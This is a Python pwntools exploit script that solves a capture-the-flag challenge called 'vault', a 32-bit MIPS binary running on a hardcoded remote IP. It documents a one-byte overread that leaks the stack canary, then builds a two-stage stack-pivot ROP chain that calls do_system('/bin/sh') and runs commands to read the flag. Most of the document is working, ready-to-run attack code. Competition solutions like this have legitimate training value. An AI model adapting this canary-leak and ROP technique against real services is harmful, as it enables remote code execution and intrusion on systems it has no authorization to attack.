#!/usr/bin/env python3
"""
CNCC 2026 — PWN #Beta — "vault" (32-bit little-endian MIPS, static)
Remote: 169.58.126.107:5005

Vulnerability
-------------
`vuln()` allocates a 104-byte frame, sets s8 = sp, and:
    read(0, s8+28, 65)      # name   -> overwrites canary[0] at s8+92
    printf("Hello, %s", s8+28)   # leaks canary[1:4] + saved s8
    read(0, s8+28, 100)     # message -> full control of canary / saved s8 / ra

The name read is one byte too long (65 into a 64-byte slot up to the canary),
so the leak exposes canary bytes 1..3 and the saved s8. The message read then
lets us rewrite the canary, saved s8, and saved ra, giving a two-stage epilogue
and an arbitrary "set s8 / jump" gadget.

Remote build note
-----------------
The handout binary is NOT the remote binary: the remote has _gp = 0x4A9370
(handout 0x4A9C60) and its libc is the handout's shifted by -0x480 (only gp
constants differ). Verified via the arbitrary-read primitive:
    printf   = 0x409110   read = 0x4272f0   puts = 0x40fae0
    do_system= 0x408700   (glibc do_system / system core)
Gadget (handout 0x402a84 - 0x480):
    0x402604: lw a0,64(s8); lw t9,60(s8); jalr t9;  (delay: li s1,-1)

Exploit
-------
Two-stage epilogue:
    stage 1 (0x400ba8): s8 = msg[68:72] = X = buf-20, ra = msg[72:76] = 0x400ba8
    stage 2 (0x400ba8): s8 = [X+96] = msg[76:80] = Y = buf-56,
                        ra = [X+100] = msg[80:84] = 0x402604,
                        sp = X+104 = s8+112
    gadget 0x402604:    t9 = [Y+60] = msg[4:8] = do_system
                        a0 = [Y+64] = msg[8:12] = command pointer
                        jalr t9 -> do_system(a0)

Key trick: after the epilogue sp = s8+104, so any libc function called through
the gadget runs with its stack frame *below* sp, overwriting the message buffer
at buf = s8+28. Placing "/bin/sh" there gets clobbered by do_system's 888-byte
frame (that is why the naive a0=buf+8 chain silently failed). Instead we put the
string at msg[84:92] = s8+112, which is exactly the post-stage-2 sp and is
*above* do_system's frame, so it survives.

Usage:
    python3 solve.py                 # default 169.58.126.107:5005
    python3 solve.py --host H --port P
"""
import argparse
import re
import socket
import sys
import time

from pwn import context, p32, remote, u32

context.log_level = "error"
context.arch = "mips"
context.endian = "little"
context.bits = 32

# --- remote constants (shifted build, verified by arbitrary read) ---
DO_SYSTEM = 0x408700  # glibc do_system core
GADGET = 0x402604  # lw a0,64(s8); lw t9,60(s8); jalr t9
EPILOGUE = 0x400BA8  # move sp,s8; lw ra,100(sp); lw s8,96(sp); addiu sp,sp,104; jr ra

# frame offsets (relative to buf = s8+28)
OFF_CANARY = 64  # s8+92
OFF_SAVED_S8 = 68  # s8+96
OFF_SAVED_RA = 72  # s8+100
CMD_OFF = 84  # msg[84:92] = s8+112, above post-stage-2 sp


def start(host, port):
    io = remote(host, port, timeout=10)
    try:
        io.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except Exception:
        pass
    return io


def leak(io):
    """Send 65 'A's, parse canary[1:4] + saved s8 from the 'Hello, %s' leak."""
    io.recvuntil(b"Enter your name: ", timeout=8)
    io.send(b"A" * 64 + b"\x41")
    data = io.recvuntil(b"Leave a message for the vault keeper: ", timeout=8)
    if b"Hello, " not in data:
        return None
    body = data.split(b"Hello, ", 1)[1].split(b"\n", 1)[0]
    if len(body) < 75:
        return None
    canary = b"\x00" + body[65:68]  # canary[0] is always 0x00
    saved_s8 = u32(body[68:72])
    buf = saved_s8 - 76  # buf = s8+28, and saved_s8 = s8+104
    return canary, buf


def build_payload(canary, buf):
    msg = bytearray(100)
    msg[4:8] = p32(DO_SYSTEM)  # gadget t9  = [Y+60] = [buf+4]
    msg[8:12] = p32(buf + CMD_OFF)  # gadget a0 = [Y+64] = [buf+8]
    msg[OFF_CANARY : OFF_CANARY + 4] = canary
    msg[OFF_SAVED_S8 : OFF_SAVED_S8 + 4] = p32(buf - 20)  # stage-2 sp (X)
    msg[OFF_SAVED_RA : OFF_SAVED_RA + 4] = p32(EPILOGUE)  # stage-1 ra
    msg[76:80] = p32(buf - 56)  # stage-2 s8 (Y) for the gadget
    msg[80:84] = p32(GADGET)  # stage-2 ra -> gadget
    msg[CMD_OFF : CMD_OFF + 8] = b"/bin/sh\x00"
    return bytes(msg)


def exploit(host, port, command=b"cat /flag/flag.txt; echo __END__\n", timeout=2.5):
    io = start(host, port)
    try:
        r = leak(io)
        if r is None:
            return None, b""
        canary, buf = r
        io.send(build_payload(canary, buf))
        time.sleep(0.5)
        try:
            io.recvrepeat(0.6)  # drain "Message received."
        except Exception:
            pass
        io.send(command)
        time.sleep(0.6)
        try:
            out = io.recvrepeat(timeout)
        except Exception:
            out = b""
        return buf, out
    finally:
        try:
            io.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser(description="PWN#Beta vault exploit")
    ap.add_argument("--host", default="169.58.126.107")
    ap.add_argument("--port", type=int, default=5005)
    ap.add_argument("--cmd", default=None, help="command to run in the shell")
    args = ap.parse_args()

    cmd = (args.cmd.encode() + b"\n") if args.cmd else b"cat /flag/flag.txt; echo __END__\n"
    buf, out = exploit(args.host, args.port, cmd)
    if buf is None:
        print("[-] leak failed (unexpected banner / connection issue)")
        sys.exit(1)

    m = re.search(rb"CTF\{[^}]*\}", out)
    if m:
        print("[+] FLAG: %s" % m.group(0).decode())
        return

    print("[-] no CTF{...} in output (buf=%#x). Raw output:" % buf)
    print(out.decode("latin1", "replace"))
    sys.exit(1)


if __name__ == "__main__":
    main()
